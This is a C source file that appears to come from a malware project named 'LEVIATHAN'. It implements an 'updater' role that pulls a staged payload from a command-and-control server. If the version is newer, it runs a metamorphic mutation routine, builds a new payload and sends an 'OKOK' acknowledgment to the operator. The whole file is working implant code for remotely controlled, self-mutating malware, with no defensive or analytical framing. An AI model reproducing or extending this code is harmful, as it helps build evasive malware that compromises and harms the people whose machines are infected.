/*
 * LEVIATHAN — UPDATER (Tier 13, Special)
 * Orchestrates staged payload version roll. Pulls an optional
 * staged-update descriptor from C2; if it carries a newer version tag
 * than ours, hands the payload to the builder for re-seed + flash and
 * ships an "OKOK" acknowledgment back to the operator.
 *
 * Rejects older or equal-version descriptors — never regress.
 *
 * Framing: [u32 magic=0x55504441 "UPDA"][u32 version][optional payload]
 */

#include "../include/roles.h"

#define LV_VERSION_TAG 0x03000000u     /* 3.0.0.0 = current "APOCALYPSE" */

void lv_role_updater(void) {
    u8 *cmd = NULL;
    u32 cmd_len = 0;
    if (!lv_c2_recv(&cmd, &cmd_len) || !cmd || cmd_len < 8) {
        if (cmd) HeapFree(GetProcessHeap(), 0, cmd);
        return;
    }

    if (*(u32 *)cmd != 0x55504441) {       /* "UPDA" */
        HeapFree(GetProcessHeap(), 0, cmd);
        return;
    }

    u32 remote_version = *(u32 *)(cmd + 4);
    if (remote_version == 0 || remote_version <= LV_VERSION_TAG) {
        HeapFree(GetProcessHeap(), 0, cmd);
        return;       /* stale / current — nothing to do */
    }

    lv_builder_metamorphic_mutate(cmd + 8, cmd_len - 8);
    lv_builder_flash_create();

    u8 ack[8];
    *(u32 *)(ack)      = 0x4F4B4F4B;       /* "OKOK" */
    *(u32 *)(ack + 4)  = remote_version;
    lv_c2_send(ack, sizeof(ack));

    HeapFree(GetProcessHeap(), 0, cmd);
}
